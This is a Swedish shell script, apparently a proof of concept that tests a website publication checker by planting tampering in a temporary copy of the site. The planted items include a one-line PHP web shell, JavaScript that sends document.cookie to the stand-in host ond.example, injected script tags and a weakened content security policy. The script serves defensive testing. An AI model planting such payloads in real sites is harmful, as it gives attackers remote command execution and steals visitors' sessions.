#!/bin/sh
# PoC för publiceringskontrollen (R05): visar att verktyget upptäcker
# manipulation. Allt sker i en tillfällig katalog; förrådet ändras inte.
#   docs/poc/verktyg.sh TILLFÄLLIG_KATALOG
set -e
ROT="$(cd "$(dirname "$0")/../.." && pwd)"; T="$1"
rm -rf "$T"; mkdir -p "$T/kopia" "$T/forrad"
VERKTYG="$ROT/verktyg/kontrollera_publicering.py"

echo '== --katalog: oförändrad kopia av publika filer'
git -C "$ROT" ls-files -z | grep -zvE '^(README\.md|SECURITY\.md|\.gitignore|\.gitattributes|verktyg/|\.githooks/|docs/)' \
  | (cd "$ROT" && xargs -0 cp --parents -t "$T/kopia")
python3 "$VERKTYG" --katalog "$T/kopia" 2>/dev/null || true

echo '== --katalog: inplanterad fil, ändrat skript, borttagen fil'
printf '<?php system($_GET[0]);' > "$T/kopia/bilder/x.php"
printf '\nfetch("https://ond.example/?"+document.cookie)\n' >> "$T/kopia/js/main.js"
rm "$T/kopia/robots.txt"
python3 "$VERKTYG" --katalog "$T/kopia" 2>/dev/null || true

echo '== --lokalt: ren klon av HEAD'
git clone -q "$ROT" "$T/forrad"
cd "$T/forrad"
python3 verktyg/kontrollera_publicering.py --lokalt 2>/dev/null || true

echo '== --lokalt: nio planterade fel'
python3 - <<'E'
import re
def ed(p, f):
    s = open(p, encoding='utf-8').read(); t = f(s); assert t != s, p
    open(p, 'w', encoding='utf-8').write(t)
ed('artiklar.html', lambda s: s.replace("default-src 'none'", "default-src 'self'", 1))
ed('404.html', lambda s: s.replace('content="no-referrer"', 'content="origin"'))
ed('index.html', lambda s: s.replace('</body>', '<script>alert(1)</script><img src="https://ond.example/x.png"></body>'))
ed('js/main.js', lambda s: s + "\n/* innerHTML i en kommentar ska inte larma */\ndocument.body.innerHTML = x;\n")
ed('css/style.css', lambda s: s + "\na{background:url(https://ond.example/s)}\n")
ed('bilder/logo.svg', lambda s: s.replace('<defs>', '<script>1</script><defs>', 1))
ed('leverantorsinfo.html', lambda s: s.replace('<h1', '\u202e<h1', 1))
ed('sitemap.xml', lambda s: s.replace('artiklar.html</loc>', 'finns-inte.html</loc>', 1))
ed('.well-known/security.txt', lambda s: re.sub(r'Expires: \S+', 'Expires: 2026-11-20T00:00:00.000Z', s))
E
git add -A
python3 verktyg/kontrollera_publicering.py --lokalt 2>/dev/null || true
